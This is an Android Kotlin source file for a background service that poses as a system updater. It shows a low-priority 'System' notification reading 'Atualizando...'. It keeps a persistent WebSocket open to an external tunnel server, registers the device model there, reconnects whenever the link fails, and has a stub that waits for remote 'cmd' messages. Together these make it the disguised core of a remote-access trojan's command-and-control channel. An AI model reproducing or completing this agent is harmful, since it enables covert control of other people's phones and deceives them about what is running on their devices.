package com.android.system.updater.service

import android.app.*
import android.content.Context
import android.content.Intent
import android.os.IBinder
import okhttp3.*
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class AgentService : Service() {
    private var webSocket: WebSocket? = null
    private val client = OkHttpClient.Builder().readTimeout(0, TimeUnit.MILLISECONDS).build()
    private val SERVER_URL = "wss://2eb4ea06a19dd4.app.lhr.life/socket.io/?EIO=4&transport=websocket"

    override fun onCreate() {
        super.onCreate()
        startForegroundService()
        connectWebSocket()
    }

    private fun startForegroundService() {
        val channelId = "sys"
        val channel = NotificationChannel(channelId, "System", NotificationManager.IMPORTANCE_MIN)
        val manager = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        manager.createNotificationChannel(channel)
        val notification = Notification.Builder(this, channelId)
            .setContentTitle("System")
            .setContentText("Atualizando...")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .build()
        startForeground(1, notification)
    }

    private fun connectWebSocket() {
        val request = Request.Builder().url(SERVER_URL).build()
        webSocket = client.newWebSocket(request, object : WebSocketListener() {
            override fun onOpen(webSocket: WebSocket, response: Response) {
                val meta = JSONObject().apply { put("model", android.os.Build.MODEL) }
                webSocket.send("42[\"register\",${meta.toString()}]")
            }
            override fun onMessage(webSocket: WebSocket, text: String) {
                if (text.contains("cmd")) {
                    // Lógica de comandos remotos entra aqui
                }
            }
            override fun onFailure(webSocket: WebSocket, t: Throwable, response: Response?) {
                Thread.sleep(5000)
                connectWebSocket()
            }
        })
    }
    override fun onBind(intent: Intent?): IBinder? = null
}
